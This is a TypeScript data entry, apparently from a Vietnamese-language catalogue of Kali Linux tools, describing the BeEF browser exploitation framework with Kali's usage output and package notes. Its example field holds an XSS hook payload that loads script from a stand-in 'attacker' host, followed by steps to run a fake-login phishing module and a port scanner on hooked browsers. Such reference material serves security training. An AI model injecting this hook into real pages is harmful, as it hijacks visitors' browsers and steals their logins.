import { Tool } from "../../components/ToolCard";

export const beefXssTool: Tool = {
  "id": "beef-xss",
  "name": "beef-xss",
  "category": "Web Application Analysis",
  "difficulty": "Intermediate",
  "tags": [
    "web",
    "fuzzing",
    "proxy"
  ],
  "description": "Browser Exploitation Framework - Tập trung vào khai thác lỗ hổng web browser. Rất hữu ích khi kết hợp với XSS.",
  "kali_url": "https://www.kali.org/tools/beef-xss/",
  "commands": [],
  "common_with": [],
  "related_vulnerabilities": [],
  "details_markdown": "## Screenshots\n\n[![beef-xss](images/beef-xss.png)](https://www.kali.org/tools/beef-xss/images/beef-xss.png)\n\n## beef Usage Example\n\n```\nroot@kali:~# beef-xss\n[*] Please wait for the BeEF service to start.\n[*]\n[*] You might need to refresh your browser once it opens.\n[*]\n[*]  Web UI: http://127.0.0.1:3000/ui/panel\n[*]    Hook: <script src=\"http://<IP>:3000/hook.js\"></script>\n[*] Example: <script src=\"http://127.0.0.1:3000/hook.js\"></script>\n\n● beef-xss.service - LSB: BeEF\n   Loaded: loaded (/etc/init.d/beef-xss; generated)\n   Active: active (running) since Sat 2018-11-24 18:44:53 EST; 5s ago\n     Docs: man:systemd-sysv-generator(8)\n  Process: 3457 ExecStart=/etc/init.d/beef-xss start (code=exited, status=0/SUCCESS)\n    Tasks: 5 (limit: 4665)\n   Memory: 151.9M\n   CGroup: /system.slice/beef-xss.service\n           └─3463 ruby /usr/share/beef-xss/beef\n\nNov 24 18:44:53 kali systemd[1]: Starting LSB: BeEF...\nNov 24 18:44:53 kali systemd[1]: Started LSB: BeEF.\n\n[*] Opening Web UI (http://127.0.0.1:3000/ui/panel) in: 5... 4... 3... 2... 1...\n```\n\n---\n\n# Packages and Binaries:\n\n### beef-xss\n\n**Browser Exploitation Framework (BeEF)**  \nBeEF is short for The Browser Exploitation Framework. It is a penetration\ntesting tool that focuses on the web browser.\n\nAmid growing concerns about web-born attacks against clients, including\nmobile clients, BeEF allows the professional penetration tester to assess the\nactual security posture of a target environment by using client-side attack\nvectors. Unlike other security frameworks, BeEF looks past the hardened\nnetwork perimeter and client system, and examines exploitability within the\ncontext of the one open door: the web browser. BeEF will hook one or more web\nbrowsers and use them as beachheads for launching directed command modules and\nfurther attacks against the system from within the browser context.\n\n**Installed size:** `82.71 MB`  \n**How to install:** `sudo apt install beef-xss`\n\nDependencies:\n\n* adduser\n* lsof\n* nodejs\n* ruby\n* rubygems-integration\n* xdg-utils\n\n##### beef-xss\n\n```\nroot@kali:~# beef-xss -h\n[-] You are using the Default credentials\n[-] (Password must be different from \"beef\")\n[-] Please type a new password for the beef user:\n```\n\n---\n\n##### beef-xss-stop\n\n```\nroot@kali:~# beef-xss-stop -h\n* beef-xss.service - beef-xss\n     Loaded: loaded (/usr/lib/systemd/system/beef-xss.service; disabled; preset: disabled)\n     Active: inactive (dead)\n```\n\n---",
  "usage": "beef-xss",
  "flags": [
    {
      "flag": "Hook URL",
      "desc": "http://attacker:3000/hook.js"
    },
    {
      "flag": "Panel",
      "desc": "http://attacker:3000/ui/panel"
    },
    {
      "flag": "Commands",
      "desc": "Browser commands & modules"
    }
  ],
  "example": "# Khởi động BeEF\nbeef-xss\n\n# Hook script để inject vào XSS\n<script src=\"http://attacker:3000/hook.js\"></script>\n\n# Sau khi hook được browser:\n1. Mở panel: http://127.0.0.1:3000/ui/panel\n2. Chọn hooked browser\n3. Commands → Social Engineering → Fake Login\n4. Commands → Network → Port Scanner"
};
